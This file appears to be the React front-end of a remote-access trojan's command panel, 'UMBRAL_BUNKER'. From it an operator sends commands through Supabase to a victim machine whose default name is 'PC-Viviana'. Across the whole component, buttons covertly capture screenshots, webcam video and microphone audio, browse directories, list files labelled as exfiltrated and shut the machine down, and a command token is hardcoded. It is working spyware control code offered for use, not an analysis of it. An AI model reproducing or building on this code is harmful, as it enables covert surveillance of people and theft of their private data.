"use client";
import { useState, useEffect, useRef } from "react";
import { supabase } from "@/lib/supabaseClient";
import { Toaster, toast } from "sonner";

const TOKEN = "UmbRaL_S0v3r3igN_Key_2026_!#zX97";

export default function UmbralBunkerMobile() {
  const [nodeID, setNodeID] = useState("PC-Viviana");
  const [logs, setLogs] = useState<string[]>([]);
  const [status, setStatus] = useState("IDLE");
  const [media, setMedia] = useState<{ url: string; type: string } | null>(
    null,
  );
  const [files, setFiles] = useState<string[]>([]);
  const [path, setPath] = useState("C:\\");
  const logEndRef = useRef<HTMLDivElement>(null);

  const addLog = (m: string) =>
    setLogs((p) => [
      `[${new Date().toLocaleTimeString()}] ${m}`,
      ...p.slice(0, 20),
    ]);
  useEffect(() => {
    logEndRef.current?.scrollIntoView({ behavior: "smooth" });
  }, [logs]);

  const runCmd = async (type: string, payload: string = "") => {
    setStatus("ENGAGED");
    addLog(`INYECTANDO: ${type}...`);
    const { data: id, error } = await supabase.rpc("send_shadow_command", {
      p_node: nodeID,
      p_cmd: type,
      p_token: TOKEN,
      p_payload: payload,
    });
    if (error) {
      toast.error("Error de Autoridad");
      return;
    }
    if (id) listen(id, type);
  };

  const listen = (id: string, type: string) => {
    const int = setInterval(async () => {
      const { data } = await supabase.rpc("check_command_status", {
        p_id: id,
        p_token: TOKEN,
      });
      if (data?.[0]?.status === "COMPLETED") {
        clearInterval(int);
        setStatus("SUCCESS");
        addLog(`EXITO: ${type}_RECONSTRUIDO`);
        if (data[0].result_url) setMedia({ url: data[0].result_url, type });
        if (data[0].result_payload) {
          try {
            setFiles(JSON.parse(data[0].result_payload));
            setMedia(null);
          } catch (e) {
            addLog("!! ERROR_PARSING");
          }
        }
      }
    }, 2500);
  };

  return (
    <div className="min-h-screen bg-transparent text-blue-400 font-mono p-4 md:p-10 selection:bg-blue-500/30">
      <Toaster theme="dark" position="top-center" />

      <header className="mb-6 border-b border-blue-900/40 pb-4 flex flex-col items-center">
        <h1 className="text-3xl font-[1000] italic text-white uppercase tracking-tighter">
          UMBRAL_BUNKER{" "}
          <span className="text-blue-600 text-xs">v4.7_FORCE</span>
        </h1>
        <p className="text-[8px] tracking-[0.6em] text-blue-900 mt-2 font-black">
          NÚCLEO DE CONTROL MÓVIL SINCRO
        </p>
      </header>

      <div className="grid grid-cols-1 md:grid-cols-12 gap-6">
        {/* PANEL DE CONTROL */}
        <div className="md:col-span-3 space-y-4 order-2 md:order-1">
          <div className="bg-blue-950/10 border border-blue-900/30 p-5 rounded-[30px] shadow-2xl">
            <p className="text-[9px] font-black text-blue-500 mb-2 uppercase italic tracking-widest">
              Identidad_Nodo
            </p>
            <input
              value={nodeID}
              onChange={(e) => setNodeID(e.target.value)}
              className="w-full bg-black border-b border-blue-800 p-2 text-blue-200 outline-none focus:border-white transition-all text-sm font-bold"
            />
          </div>

          <div className="grid grid-cols-2 md:grid-cols-1 gap-2">
            {["SCREENSHOT", "WEBCAM", "VIDEO", "LISTEN"].map((c) => (
              <button
                key={c}
                onClick={() => runCmd(c)}
                className="py-6 bg-blue-900/5 border border-blue-900/20 hover:bg-blue-600 hover:text-black transition-all uppercase font-black text-[11px] rounded-[20px] active:scale-95 shadow-lg"
              >
                {c}
              </button>
            ))}
          </div>

          <div className="pt-4 border-t border-blue-900/20">
            <input
              value={path}
              onChange={(e) => setPath(e.target.value)}
              className="w-full bg-black border border-yellow-900/30 p-3 text-[10px] text-yellow-600 outline-none mb-2 rounded-xl"
            />
            <button
              onClick={() => runCmd("EXPLORE", path)}
              className="w-full py-5 border border-yellow-900/50 text-yellow-600 hover:bg-yellow-600 hover:text-black font-black uppercase text-[10px] rounded-[20px]"
            >
              Explorar_Directorio
            </button>
          </div>

          <button
            onClick={() => {
              if (confirm("¿APAGAR NODO?")) runCmd("SHUTDOWN");
            }}
            className="w-full py-5 border border-red-900/50 text-red-600 hover:bg-red-600 hover:text-white font-black uppercase text-[10px] rounded-[20px]"
          >
            💀 Protocolo_SHUTDOWN
          </button>
        </div>

        {/* MONITOR PRINCIPAL */}
        <div className="md:col-span-6 order-1 md:order-2">
          <div className="aspect-square md:aspect-video bg-black border border-blue-900/30 rounded-[50px] overflow-hidden flex items-center justify-center relative shadow-[0_0_100px_rgba(0,0,0,1)]">
            {media ? (
              media.type === "VIDEO" ? (
                <video
                  src={media.url}
                  controls
                  autoPlay
                  className="w-full h-full object-contain"
                />
              ) : media.type === "LISTEN" ? (
                <audio src={media.url} controls className="w-full px-10" />
              ) : (
                <img
                  src={media.url}
                  className="w-full h-full object-contain animate-in fade-in duration-500"
                  alt="Feed"
                />
              )
            ) : files.length > 0 ? (
              <div className="w-full h-full p-8 overflow-y-auto bg-black/90">
                <p className="text-yellow-600 text-[10px] mb-4 font-black border-b border-yellow-900/40 pb-2">
                  {" "}
                  FILES_EXFILTRATED_SUCCESS:
                </p>
                <div className="grid grid-cols-1 gap-1">
                  {files.map((f, i) => (
                    <p
                      key={i}
                      className="text-[10px] text-yellow-500/60 truncate py-2 border-b border-white/5 hover:text-white transition-colors"
                    >
                      📂 {f}
                    </p>
                  ))}
                </div>
              </div>
            ) : (
              <div className="text-center opacity-10 scale-75 md:scale-100">
                <p className="text-8xl mb-4">🛰️</p>
                <p className="text-[10px] font-black uppercase tracking-[1em]">
                  Esperando Señal...
                </p>
              </div>
            )}

            <div className="absolute bottom-10 left-10 flex gap-2">
              <span className="bg-black/60 backdrop-blur-md px-4 py-1.5 rounded-full text-[8px] border border-blue-500/20 text-blue-500 font-black">
                FEED_PRIMARY: {nodeID}
              </span>
            </div>
          </div>
        </div>

        {/* CONSOLA DE LOGS */}
        <div className="md:col-span-3 order-3">
          <div className="bg-black/60 border border-blue-900/20 p-6 rounded-[35px] h-56 md:h-[650px] flex flex-col">
            <p className="text-[9px] font-black mb-4 border-b border-blue-900/20 pb-2 text-blue-800 uppercase italic">
              Intel_Audit_Logs
            </p>
            <div className="flex-1 overflow-y-auto space-y-2 pr-2 scrollbar-hide">
              {logs.map((l, i) => (
                <p
                  key={i}
                  className={`text-[9px] font-bold leading-tight ${l.includes("!!") ? "text-red-700" : "text-blue-500/50"}`}
                >
                  {l}
                </p>
              ))}
              <div ref={logEndRef} />
            </div>
          </div>
        </div>
      </div>
    </div>
  );
}
